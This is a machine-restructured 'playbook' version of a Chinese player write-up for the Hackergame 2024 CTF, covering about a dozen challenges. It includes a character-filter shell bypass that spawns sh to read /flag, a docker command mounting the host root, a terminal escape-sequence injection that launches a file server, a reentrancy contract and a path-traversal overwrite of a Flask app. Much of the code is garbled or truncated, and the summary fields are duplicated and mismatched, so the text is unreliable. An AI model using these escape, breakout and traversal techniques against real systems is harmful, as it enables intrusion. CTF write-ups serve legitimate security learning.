# 我的 Hackergame 2024 writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-82F2485F3B31DF3B`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/huige233/writeup.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/huige233/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

1.查询中科大图书馆管理网站可得 12 简单搜索招新主页可得 简单翻找js base64转换可得<REDACTED_FLAG>

## Concept

1.查询中科大图书馆管理网站可得 12 简单搜索招新主页可得 简单翻找js base64转换可得<REDACTED_FLAG>

## Objective

Reproduce the documented solution for 我的 Hackergame 2024 writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 比大小王
- PowerfulShell
- PowerfulShell (command 2)
- 惜字如金 3.0

## Tools

python, file, docker, z3

## Phases

### analysis: 比大小王

简单写了个js脚本 控制台打开输入即可 一点小抱怨 本题在输入过快的情况下会说时空穿越 最后乱填的40过了

```js
(() => {
  const state = {
    inputs: [],
    autoPlay: true,
    delay: 40,
    score1: 0,
  };

  function autoChooseAnswer() {
    if (!state.autoPlay) return;

    const value1 = parseFloat(document.getElementById('value1').textContent);
    const value2 = parseFloat(document.getElementById('value2').textContent);

    let choice = value1 ';
    state.inputs.push(choice);

    document.getElementById('answer').textContent = choice;
    document.getElementById('answer').style.backgroundColor = '#5e5';

    state.score1 = state.inputs.length;
    document.getElementById('score1').textContent = state.score1;
    document.getElementById('progress1').style.width = `${state.score1}%`;

    if (state.score1 === 100) {
      submitAnswer();
    } else {
      setTimeout(() => loadNextQuestion(), state.delay);
    }
  }

  function loadNextQuestion() {
    const nextValues = state.values[state.inputs.length];
    if (!nextValues) return;

    document.getElementById('value1').textContent = nextValues[0];
    document.getElementById('value2').textContent = nextValues[1];
    document.getElementById('answer').textContent = '?';
    document.getElementById('answer').style.backgroundColor = '#fff';

    setTimeout(autoChooseAnswer, state.delay);
  }

  function submitAnswer() {
    fetch('/submit', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ inputs: state.inputs }),
    })
    .then(response => response.json())
    .then(data => {
      console.log(data.message);
      document.getElementById('dialog').textContent = data.message;
      document.getElementById('dialog').style.display = 'flex';
    })
    .catch(error => {
      console.log('提交失败，请刷新页面重试');
      document.getElementById('dialog').textContent = '提交失败，请刷新页面重试';
      document.getElementById('dialog').style.display = 'flex';
    });
  }

  function startAutoPlay() {
    fetch('/game', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({})
    })
    .then(response => response.json())
    .then(data => {
      state.values = data.values;
      state.startTime = data.startTime * 1000;
      document.getElementById('value1').textContent = state.values[0][0];
      document.getElementById('value2').textContent = state.values[0][1];
      setTimeout(autoChooseAnswer, state.delay);
    });
  }
  startAutoPlay();
})();
```

### exploitation: PowerfulShell

这里贴出Powershell代码 可以看到禁用了非常多的字符 检查环境发现~的目录是/players 已知$- = hB 有以下构造 构造了一个sh指令 后续就是简单的cd ..和cat /flag了

Documented artifact:
#!/bin/bash

FORBIDDEN_CHARS="'\";,.%^*?!@#%^&()> '
        if ! read input; then
            echo "EOF detected, exiting..."
            break
        fi
        if [[ $input =~ [$FORBIDDEN_CHARS] ]]; then
            echo "Not Powerful Enough :)"
            exit
        else
            eval $input
        fi
    done
}

PowerfulShell

### exploitation: PowerfulShell (command 2)

这里贴出Powershell代码 可以看到禁用了非常多的字符 检查环境发现~的目录是/players 已知$- = hB 有以下构造 构造了一个sh指令 后续就是简单的cd ..和cat /flag了

Documented artifact:
__=~
___=$-
____=$[-1+1]
`${__:7:1}${___:____:1}`

### analysis: 惜字如金 3.0

唉xzrj 唉万恶的出题人还在我写题的时候问我写出来没有 太万恶了 只写了A 以下是还原后的文本

```text
#!/usr/bin/python3                                                              
                                                                                
import atexit, base64, flask, itertools, os, re                                 
                                                                                
                                                                                
def crc(input: bytes) -> int:                                                   
    poly, poly_degree = 'AaaaaaAaaaAAaaaaAAAAaaaAAAaAaAAAAaAAAaaAaaAaaAaaA', 48 
    assert len(poly) == poly_degree + 1 and poly[0] == poly[poly_degree] == 'A' 
    flip = sum(['a', 'A'].index(poly[i + 1]) > 1) ^ (flip if digest & 1 == 1 else 0)           
    return digest ^ (1  bytes:                                                
    digest = crc(input)                                                         
    u2, u1, u0 = 0xCb4EcdfD0A9F, 0xa9dec1C1b7A3, 0x60c4B0aAB4Bf                 
    assert (u2, u1, u0) == (223539323800223, 186774198532003, 106397893833919)  
    digest = (digest * (digest * u2 + u1) + u0) % (1  bytes:                                                
    pat, repl = rb'([B-DF-HJ-NP-TV-Z])\1*(E(?![A-Z]))?', rb'\1'                 
    return re.sub(pat, repl, input, flags=re.IGNORECASE)                        
                                                                                
                                                                                
paths: list[bytes] = []                                                         
                                                                                
xzrj_bytes: bytes = bytes()                                                     
                                                                                
with open(__file__, 'rb') as f:                                                 
    for row in f.read().splitlines():                                           
        row = (row.rstrip() + b' ' * 80)[:80]                                   
        path = base64.b85encode(hash(row)) + b'.txt'                            
        with open(path, 'wb') as pf:                                            
            pf.write(row)                                                       
            paths.append(path)                                                  
            xzrj_bytes += xzrj(row) + b'\r\n'                                   
                                                                                
    def clean():                                                                
        for path in paths:                                                      
            try:                                                                
                os.remove(path)                                                 
            except FileNotFoundError:                                           
                pass                                                            
                                                                                
    atexit.register(clean)                                                      
                                                                                
                                                                                
bp: flask.Blueprint = flask.Blueprint('answer_a', __name__)                     
                                                                                
                                                                                
@bp.get('/answer_a.py')                                                         
def get() -> flask.Response:                                                    
    return flask.Response(xzrj_bytes, content_type='text/plain; charset=UTF-8') 
                                                                                
                                                                                
@bp.post('/answer_a.py')
```

### analysis: 无法获得的秘密

根据题干所说 只能使用键盘输入 视频输出 找到了一个项目 下载拆解网页后使用js minifier压缩文件 然后打包转换base64后传输 在novnc上跑喷泉码 输入使用脚本 题外话：本题的环境其实有websocket提供 可以用ws快速传输

```text
import time
import pyautogui

# 读取文件内容
with open('b.txt', 'r', encoding='utf-8') as file:
    content = file.read()

# 等待一段时间以切换到 noVNC 窗口
print("请在 5 秒内切换到 noVNC 窗口...")
time.sleep(5)
pyautogui.PAUSE = 0
# 模拟键盘输入
pyautogui.typewrite(content, interval=0.00001)  # interval 设置每个字符输入间隔
```

### analysis: Docker for Everyone Plus

啧啧 今年真的是超级加倍啊这个docker 仔细检查环境发现 被限制使用极少的指令来实现docker的功能 简单制作一个镜像 使用rz上传到题目环境中 执行命令 挂载镜像后login cat /outside/flag即可得到

```bash
cat alpine0.tar | sudo /usr/bin/docker image load
sudo /usr/bin/docker run --rm -u 1000:1000 -it --ipc=host --device /dev/vdb -v /:/outside alpine0
```

### analysis: 转账又失败

仔细阅读题目源码后发现 需要进行重入攻击来完成让转账失败 这里给出我的合约

Documented artifact:
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract BatchTransfer {
    mapping(address => uint256) public pendingWithdrawals;

    function batchTransfer(address payable[] calldata recipients, uint256[] calldata amounts) external payable {
        (bool success,) = recipients[0].<REDACTED_FLAG>("");
        require(success, "Transfer failed");
    }

    receive() external payable {
        address payable[] memory recipients = new address payable[](1);
        recipients[0] = payable(this);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = msg.value;
        this.<REDACTED_FLAG>(recipients, amounts);
    }
}

### analysis: 不太分布式的软总线

Flag1没什么好说的 就直接对着总线发送 Please give me flag1即可 不过要注意需要添加--system参数以发送到系统上 Flag2需要先创建管道然后传输dbus指令 flag3的话 需要不附带任何参数的情况下向终端发送 而且不能使用gdbus命令 自己实现一个就好 需要注意的点就是 需要get的是DBUS_BUS_SYSTEM而不是DBUS_BUS_SESSION

```text
#include 
#include 
#include 
#include 

int main(int argc, char* argv[])
{
    int pipedes1[2];
    int returnstatus1 = pipe(pipedes1);
    char pipe1writemessage[30] = "Please give me flag2\n";
    char pipestr[42];
    sprintf(pipestr, "%d", pipedes1[0]);

    if (fork() != 0)
    {
        write(pipedes1[1], pipe1writemessage, sizeof(pipe1writemessage));
        printf("Parent writing to pipe 1 - Message is: %s\n", pipe1writemessage);

        char command[] = "gdbus call --system --dest cn.edu.ustc.lug.hack.FlagService --object-path /cn/edu/ustc/lug/hack/FlagService --method cn.edu.ustc.lug.hack.FlagService.GetFlag2 ";
        strcat(command,pipestr);
        FILE *fstream = NULL;
        char buff[1024];
        memset(buff, 0, sizeof(buff));

        if(NULL == (fstream = popen(command,"r")))
        {
            fprintf(stderr,"execute command failed: %s",strerror(3));
            return -1;
        }

        while(NULL != fgets(buff, sizeof(buff), fstream))
        {
            printf("%s",buff);
        }
        pclose(fstream);
    }
    return 0;
}
```

### analysis: 不太分布式的软总线 (command 2)

Flag1没什么好说的 就直接对着总线发送 Please give me flag1即可 不过要注意需要添加--system参数以发送到系统上 Flag2需要先创建管道然后传输dbus指令 flag3的话 需要不附带任何参数的情况下向终端发送 而且不能使用gdbus命令 自己实现一个就好 需要注意的点就是 需要get的是DBUS_BUS_SYSTEM而不是DBUS_BUS_SESSION

```text
#include 
#include 
#include 

int main()
{
    DBusError err;
    DBusConnection *conn;
    DBusMessage *msg;
    DBusMessage *reply;
    DBusMessageIter args;
    int ret;
    const char *flag;
    dbus_error_init(&err);
    conn = dbus_bus_get(DBUS_BUS_SYSTEM, &err);
    if (dbus_error_is_set(&err)) {
        fprintf(stderr, "Connection Error (%s)\n", err.message);
        dbus_error_free(&err);
    }
    if (conn == NULL) {
        return 1;
    }

    msg = dbus_message_new_method_call(
        "cn.edu.ustc.lug.hack.FlagService", // 服务名
        "/cn/edu/ustc/lug/hack/FlagService", // 路径
        "cn.edu.ustc.lug.hack.FlagService",  // 接口
        "GetFlag3");                         // 方法
    if (msg == NULL) {
        fprintf(stderr, "Message Null\n");
        return 1;
    }

    reply = dbus_connection_send_with_reply_and_block(conn, msg, -1, &err);
    dbus_message_unref(msg);
    if (dbus_error_is_set(&err)) {
        fprintf(stderr, "Error in sending message: %s\n", err.message);
        dbus_error_free(&err);
        return 1;
    }

    if (!dbus_message_iter_init(reply, &args)) {
        fprintf(stderr, "Reply has no arguments!\n");
    } else if (DBUS_TYPE_STRING != dbus_message_iter_get_arg_type(&args)) {
        fprintf(stderr, "Argument is not string!\n");
    } else {
        dbus_message_iter_get_basic(&args, &flag);
        printf("Flag: %s\n", flag);
    }
    dbus_message_unref(reply);
    dbus_connection_unref(conn);
    return 0;
}
```

### analysis: 动画分享

题目提到祖传的终端模拟器是zutty 简单对着终端发送0x03让终端误以为自己已经接受到退出指令 然后跑一个python的fileserver请求flag内容即可 改脚本一次能获取两个flag 但是flag2可能有点看运气

```text
#!/usr/bin/env python3

import socket
import time
from contextlib import closing

def send_socket(payload, host="127.0.0.1", port=8000, timeout=2.0):
    try:
        with closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
            sock.settimeout(timeout)
            sock.connect((host, port))
            sock.sendall(payload)
            return sock.recv(8192).decode()
    except Exception as e:
        return f"Error: {e}"

def main():
    POC_HEADER = b'\x1bP$q\x03\n'
    POC_ENDING = b'\x1b\\\n'
    HTTP_PORT = 7999
    
    try:
        send_socket(POC_HEADER)
        send_socket(f' | (cd / && python3 -m http.server {HTTP_PORT})\n'.encode())
        send_socket(POC_ENDING)

        time.sleep(4)
        
        response = send_socket(
            b'GET /flag2 HTTP/1.1\r\nConnection: close\r\n\r\n',
            port=HTTP_PORT
        )
        print(response)
        
    except Exception as e:
        print(f"执行过程出错: {e}")

if __name__ == "__main__":
    main()
```

### analysis: 关灯

唉 看到题目的时候就知道和以前的2D关灯有关系 一看 3D的 哈哈 简单跑个Z3

```text
from z3 import *
import numpy as np

def xor_chain(values):
    """用于处理超过3个参数的XOR，逐步构建链式XOR表达式"""
    result = values[0]
    for value in values[1:]:
        result = Xor(result, value)
    return result

def convert_switch_to_constraints(switch_array, n):
    # 创建Z3的布尔数组
    lights = [[[Bool(f'lights_{i}_{j}_{k}') for k in range(n)] for j in range(n)] for i in range(n)]
    constraints = []

    # 创建灯光状态的约束，使其符合 convert_switch_array_to_lights_array 的逻辑
    for i in range(n):
        for j in range(n):
            for k in range(n):
                neighbors = [
                    switch_array[i][j][k],
                    switch_array[i-1][j][k] if i > 0 else False,
                    switch_array[i+1][j][k] if i  0 else False,
                    switch_array[i][j+1][k] if j  0 else False,
                    switch_array[i][j][k+1] if k < n-1 else False
                ]
                # 使用 xor_chain 将 neighbors 合并为一个 Xor 表达式
                constraints.append(lights[i][j][k] == xor_chain(neighbors))
    return lights, constraints

def solve_puzzle_with_z3(lights_array):
    n = lights_array.shape[0]
    switch_array = [[[Bool(f'switch_{i}_{j}_{k}') for k in range(n)] for j in range(n)] for i in range(n)]

    # 定义灯光状态的约束
    lights, constraints = convert_switch_to_constraints(switch_array, n)
    solver = Solver()

    # 添加灯光状态与目标状态的约束
    for i in range(n):
        for j in range(n):
            for k in range(n):
                if lights_array[i][j][k] == 1:
                    solver.add(lights[i][j][k])
                else:
                    solver.add(Not(lights[i][j][k]))

    # 添加所有约束
    solver.add(constraints)

    # 检查是否有解
    if solver.check() == sat:
        model = solver.model()
        result_switch_array = np.zeros((n, n, n), dtype=np.uint8)
        for i in range(n):
            for j in range(n):
                for k in range(n):
                    if model.evaluate(switch_array[i][j][k]):
                        result_switch_array[i, j, k] = 1
        return result_switch_array
    else:
        raise ValueError("No solution found")

# 主程序
n = int(input("请输入谜题的大小 (如难度3则输入11): "))
lights_input = input("请输入谜题的lights_array (平铺字符串，只有0和1): ").strip()

# 将输入字符串转化为三维数组
lights_array = np.array(list(map(int, lights_input)), dtype=np.uint8).reshape(n, n, n)

# 使用Z3求解
solution_switch_array = solve_puzzle_with_z3(lights_array)

# 输出解谜结果
print("Solution found:")
print("Switch Array:")
print(solution_switch_array)
print("Flattened Answer:", "".join(map(str, solution_switch_array.flatten().tolist())))
```

### analysis: 禁止内卷

简单审查题目代码发现是flask的服务器 但是阅读下面的补充说明后发现没有开启DEBUG模式 所以没有办法通过PIN去直接登录管理员 但是开启了reload 所以可以通过路径穿越漏洞把原有的app.py替换掉然后网页自行重启来获取 打开burpsuite 抓包 修改传输路径为../web/app.py即可 此处给出修改后的脚本 需要注意的是 脚本中有一个清洗数据的函数 需要注释掉 不然获取到的文件不正确 解析用脚本

```text
from flask import Flask, render_template, request, flash, redirect
import json
import os
import traceback
import secrets

app = Flask(__name__)
app.secret_key = secrets.token_urlsafe(64)

UPLOAD_DIR = "/tmp/uploads"

os.makedirs(UPLOAD_DIR, exist_ok=True)

# results is a list
try:
    with open("results.json") as f:
        results = json.load(f)
except FileNotFoundError:
    results = []
    with open("results.json", "w") as f:
        json.dump(results, f)

def get_answer():
    # scoring with answer
    # I could change answers anytime so let's just load it every time
    with open("answers.json") as f:
        answers = json.load(f)
        # sanitize answer
        #for idx, i in enumerate(answers):
        #    if i < 0:
        #        answers[idx] = 0
    return answers

@app.route("/", methods=["GET"])
def index():
    return render_template("index.html", results=sorted(results))

@app.route("/submit", methods=["POST"])
def submit():
    if "file" not in request.files or request.files['file'].filename == "":
        flash("你忘了上传文件")
        return redirect("/")
    file = request.files['file']
    filename = file.filename
    filepath = os.path.join(UPLOAD_DIR, filename)
    file.save(filepath)

    answers = get_answer()
    try:
        with open(filepath) as f:
            user = json.load(f)
    except json.decoder.JSONDecodeError:
        flash("你提交的好像不是 JSON")
        return redirect("/")
    try:
        score = 100
    except:
        flash("分数计算出现错误")
        traceback.print_exc()
        return redirect("/")
    # ok, update results
    results.append(answers)
    with open("results.json", "w") as f:
        json.dump(results, f)
        data=json.load(f)
    flash(f"评测成功，你的平方差为 {data}")
    return redirect("/")
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/huige233/writeup.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/huige233/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
